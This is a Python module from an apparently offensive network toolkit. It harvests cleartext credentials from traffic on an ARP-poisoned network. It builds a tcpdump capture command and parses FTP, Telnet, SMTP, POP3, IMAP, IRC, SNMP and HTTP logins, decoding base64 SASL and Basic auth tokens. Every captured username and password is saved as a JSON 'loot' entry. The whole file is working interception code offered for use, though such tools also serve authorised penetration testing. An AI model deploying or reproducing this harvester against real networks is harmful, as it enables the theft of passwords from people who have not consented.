"""Protocol-aware cleartext credential harvesting.

The generic dsniff feed is good at ``USER``/``PASS`` pairs, but it does not
understand how each protocol frames a login.  This module reads the ASCII side
of the packets crossing the same ARP-poisoned pair and recognises the exchanges
used by FTP, SMTP, POP3, IMAP, Telnet, IRC, SNMP v1/v2c and HTTP Basic auth.

Every accepted login is de-duplicated by ``(protocol, client, host, port, user,
password)`` and emitted as one compact JSON line so the MITM feed and Loot both
receive clean entries instead of raw packets.  Nothing is decrypted, replayed or
sent; only cleartext protocols are covered.
"""

from __future__ import annotations

import base64
import binascii
import json
import re
import time
from dataclasses import dataclass, field
from urllib.parse import unquote_plus

PROTO_PORTS = {
    21: "ftp",
    23: "telnet",
    25: "smtp",
    80: "http",
    110: "pop3",
    143: "imap",
    161: "snmp",
    162: "snmp",
    194: "irc",
    3128: "http",
    6667: "irc",
    6697: "irc",
    8000: "http",
    8080: "http",
}
TCP_PORTS = tuple(sorted(port for port in PROTO_PORTS if port not in (161, 162)))
UDP_PORTS = (161, 162)
SUPPORTED = ("ftp", "smtp", "pop3", "imap", "telnet", "irc", "snmp", "http")
MAX_ENTRIES = 500

HEADER_RE = re.compile(
    r"^\d{2}:\d{2}:\d{2}\.\d+\s+IP\s+"
    r"(?P<src>\d{1,3}(?:\.\d{1,3}){3})\.(?P<sport>\d+)\s+>\s+"
    r"(?P<dst>\d{1,3}(?:\.\d{1,3}){3})\.(?P<dport>\d+):"
)
SNMP_COMMUNITY_RE = re.compile(r"\bC=(?P<community>[^\s,]+)")
BASIC_RE = re.compile(
    r"(?:Proxy-)?Authorization:\s*Basic\s+(?P<token>[A-Za-z0-9+/=]{4,})",
    re.IGNORECASE,
)
USER_RE = re.compile(r"^(?:>\s*)?(?:USER|USERNAME)\s+(?P<value>.+)$", re.IGNORECASE)
PASS_RE = re.compile(r"^(?:>\s*)?(?:PASS|PASSWORD)\s+(?P<value>.+)$", re.IGNORECASE)
NICK_RE = re.compile(r"^NICK\s+(?P<value>\S+)", re.IGNORECASE)
OPER_RE = re.compile(r"^OPER\s+(?P<user>\S+)\s+(?P<password>\S+)", re.IGNORECASE)
IMAP_LOGIN_RE = re.compile(
    r"^\S+\s+LOGIN\s+(?P<user>\"[^\"]*\"|\S+)\s+(?P<password>\"[^\"]*\"|\S+)",
    re.IGNORECASE,
)
AUTH_PLAIN_RE = re.compile(
    r"^\S*\s*AUTH(?:ENTICATE)?\s+PLAIN(?:\s+(?P<token>\S+))?", re.IGNORECASE)
AUTH_LOGIN_RE = re.compile(
    r"^\S*\s*AUTH(?:ENTICATE)?\s+LOGIN(?:\s+(?P<token>\S+))?", re.IGNORECASE)
BASE64_RE = re.compile(r"^[A-Za-z0-9+/=]{4,}$")
LOGIN_PROMPT_RE = re.compile(r"(?:login|username|user)\s*:\s*$", re.IGNORECASE)
PASS_PROMPT_RE = re.compile(r"password\s*:\s*$", re.IGNORECASE)
FORM_USER_RE = re.compile(
    r"(?:^|[?&])(?:user(?:name)?|login|email)=([^&\s]+)", re.IGNORECASE)
FORM_PASS_RE = re.compile(
    r"(?:^|[?&])(?:pass(?:word)?|pwd)=([^&\s]+)", re.IGNORECASE)

PLACEHOLDERS = {"", "-", "*", "***", "(none)", "none", "null"}


def loot_dir(paths):
    """The MITM loot folder, kept local to avoid importing :mod:`mitm`."""
    from pathlib import Path

    root = Path(paths.data) / "loot" / "mitm"
    root.mkdir(parents=True, exist_ok=True)
    try:
        root.chmod(0o700)
    except OSError:
        pass
    return root


def sniffer_argv(iface: str, target: str) -> list[str]:
    """A tcpdump process that prints the ASCII payload of login protocols."""
    expression = ["host", target, "and", "("]
    clauses = [f"tcp port {port}" for port in TCP_PORTS]
    clauses += [f"udp port {port}" for port in UDP_PORTS]
    expression.append(" or ".join(clauses))
    expression.append(")")
    return [
        "stdbuf", "-oL", "-eL", "tcpdump", "-i", iface, "-n", "-l", "-A",
        "-s", "0", "-vv", *expression,
    ]


def _clean(value: str, limit: int = 1024) -> str:
    value = str(value or "").replace("\x00", "").strip().strip("\"'")
    value = re.sub(r"[\x00-\x08\x0b-\x1f\x7f]", "", value)
    return value[:limit]


def _usable(value: str) -> bool:
    return _clean(value).lower() not in PLACEHOLDERS


def _decode_base64(token: str) -> str:
    try:
        return base64.b64decode(token, validate=True).decode("utf-8", "replace")
    except (binascii.Error, ValueError):
        return ""


@dataclass
class Entry:
    protocol: str
    client: str
    host: str
    port: int
    user: str
    password: str
    count: int = 1
    first_seen: float = field(default_factory=time.time)

    @property
    def key(self) -> tuple:
        return (self.protocol, self.client, self.host, self.port,
                self.user, self.password)

    def to_dict(self) -> dict:
        return {
            "protocol": self.protocol,
            "client": self.client,
            "host": self.host,
            "port": self.port,
            "user": self.user,
            "password": self.password,
            "count": self.count,
        }

    def line(self) -> str:
        return "[cred] " + json.dumps(self.to_dict(), sort_keys=True,
                                      separators=(",", ":"))


class Harvester:
    """Stateful parser for one ASCII packet feed.

    ``sink`` is called with a ``[cred] {json}`` line the first time a unique
    login is seen.  Repeated logins only increment the stored count.
    """

    def __init__(self, sink=None, max_entries: int = MAX_ENTRIES):
        self.sink = sink
        self.max_entries = max_entries
        self.entries: dict[tuple, Entry] = {}
        self.current: dict = {}
        self.pending: dict[tuple, dict] = {}
        self.skipped = 0

    def feed(self, raw: str) -> Entry | None:
        line = str(raw).rstrip("\r\n")
        if not line:
            return None
        match = HEADER_RE.match(line)
        if match:
            self._context(match)
            community = SNMP_COMMUNITY_RE.search(line[match.end():])
            if community and self.current.get("protocol") == "snmp":
                return self._add(
                    "snmp", self.current["client"], self.current["host"],
                    self.current["port"], "community",
                    community.group("community"))
            return None
        if not self.current:
            return None
        return self._data(line)

    def feed_text(self, text: str) -> list[Entry]:
        rows = []
        for line in str(text).splitlines():
            entry = self.feed(line)
            if entry is not None:
                rows.append(entry)
        return rows

    # -- connection and pending state -------------------------------------

    def _context(self, match: re.Match) -> None:
        src = match.group("src")
        dst = match.group("dst")
        sport = int(match.group("sport"))
        dport = int(match.group("dport"))
        if dport in PROTO_PORTS:
            protocol, client, host, port = PROTO_PORTS[dport], src, dst, dport
        elif sport in PROTO_PORTS:
            protocol, client, host, port = PROTO_PORTS[sport], dst, src, sport
        else:
            protocol, client, host, port = "", src, dst, dport
        key = (min(src, dst), max(src, dst), port)
        self.current = {
            "protocol": protocol, "client": client, "host": host,
            "port": port, "key": key,
        }
        if key not in self.pending:
            self.pending[key] = {
                "user": "", "password": "", "nick": "", "auth": "",
            }

    def _state(self) -> dict:
        key = self.current.get("key")
        return self.pending.setdefault(key, {
            "user": "", "password": "", "nick": "", "auth": "",
        })

    def _add(self, protocol: str, client: str, host: str, port: int,
             user: str, password: str) -> Entry | None:
        user = _clean(user, 256)
        password = _clean(password)
        if not _usable(user) or not _usable(password):
            self.skipped += 1
            return None
        key = (protocol, client, host, port, user, password)
        row = self.entries.get(key)
        if row is not None:
            row.count += 1
            return None
        if len(self.entries) >= self.max_entries:
            self.skipped += 1
            return None
        row = Entry(protocol, client, host, port, user, password)
        self.entries[key] = row
        if self.sink is not None:
            try:
                self.sink(row.line())
            except Exception:
                pass
        return row

    def _add_current(self, user: str, password: str,
                     protocol: str = "") -> Entry | None:
        return self._add(
            protocol or self.current.get("protocol", ""),
            self.current.get("client", ""), self.current.get("host", ""),
            int(self.current.get("port", 0) or 0), user, password)

    # -- data line parsers -------------------------------------------------

    def _data(self, line: str) -> Entry | None:
        text = _clean(line, 4096)
        if not text:
            return None
        state = self._state()
        protocol = self.current.get("protocol", "")

        if LOGIN_PROMPT_RE.match(text):
            state["wait_user"] = True
            state["wait_pass"] = False
            return None
        if PASS_PROMPT_RE.match(text):
            state["wait_pass"] = True
            return None
        if state.get("wait_user") and not USER_RE.match(text):
            state["user"] = text
            state["wait_user"] = False
            if state.get("password"):
                password, state["password"] = state["password"], ""
                return self._add_current(state["user"], password, "telnet")
            return None
        if state.get("wait_pass"):
            state["wait_pass"] = False
            if state.get("user"):
                return self._add_current(state["user"], text, "telnet")
            return None

        if text.startswith("[cred]"):
            try:
                data = json.loads(text[6:].strip())
            except ValueError:
                return None
            return self._add(
                str(data.get("protocol", "")), str(data.get("client", "")),
                str(data.get("host", "")), int(data.get("port", 0) or 0),
                str(data.get("user", "")), str(data.get("password", "")))

        # HTTP Basic auth and form/query logins.
        basic = BASIC_RE.search(text)
        if basic:
            decoded = _decode_base64(basic.group("token"))
            user, _, password = decoded.partition(":")
            return self._add_current(user, password, "http")
        form_user = FORM_USER_RE.search(text)
        form_pass = FORM_PASS_RE.search(text)
        if form_user and form_pass:
            return self._add_current(unquote_plus(form_user.group(1)),
                                     unquote_plus(form_pass.group(1)), "http")

        # IMAP tagged LOGIN.
        imap = IMAP_LOGIN_RE.match(text)
        if imap:
            return self._add_current(
                _clean(imap.group("user")).strip("\"'"),
                _clean(imap.group("password")).strip("\"'"), "imap")

        # SMTP/IMAP SASL PLAIN or LOGIN.
        plain = AUTH_PLAIN_RE.match(text)
        if plain:
            token = plain.group("token") or ""
            if token:
                decoded = _decode_base64(token)
                parts = decoded.split("\x00")
                if len(parts) >= 3:
                    return self._add_current(parts[-2], parts[-1])
                user, _, password = decoded.partition("\x00")
                return self._add_current(user, password)
            state["auth"] = "plain"
            return None
        login_auth = AUTH_LOGIN_RE.match(text)
        if login_auth:
            token = login_auth.group("token") or ""
            if token:
                state["user"] = _decode_base64(token)
                state["auth"] = "login-pass"
            else:
                state["auth"] = "login-user"
            return None
        if state.get("auth") == "plain" and BASE64_RE.match(text):
            decoded = _decode_base64(text)
            parts = decoded.split("\x00")
            if len(parts) >= 3:
                state["auth"] = ""
                return self._add_current(parts[-2], parts[-1])
            return None
        if state.get("auth") == "login-user" and BASE64_RE.match(text):
            state["user"] = _decode_base64(text)
            state["auth"] = "login-pass"
            return None
        if state.get("auth") == "login-pass" and BASE64_RE.match(text):
            password = _decode_base64(text)
            state["auth"] = ""
            return self._add_current(state.get("user", ""), password)

        # IRC operator credentials before generic USER/PASS.
        oper = OPER_RE.match(text)
        if oper:
            return self._add_current(oper.group("user"), oper.group("password"),
                                     "irc")
        nick = NICK_RE.match(text)
        if nick:
            state["nick"] = nick.group("value")
            if state.get("password"):
                password, state["password"] = state["password"], ""
                return self._add_current(state["nick"], password, "irc")
            return None

        user = USER_RE.match(text)
        if user:
            state["user"] = user.group("value")
            if protocol == "irc" and state.get("password"):
                password, state["password"] = state["password"], ""
                return self._add_current(state["user"], password, "irc")
            return None
        password = PASS_RE.match(text)
        if password:
            value = password.group("value")
            if protocol == "irc" and not state.get("user"):
                state["password"] = value
                return None
            return self._add_current(state.get("user", ""), value)
        return None


def parse_text(text: str) -> list[Entry]:
    """Parse one ASCII capture into entries; useful for offline triage/tests."""
    harvester = Harvester()
    return harvester.feed_text(text)
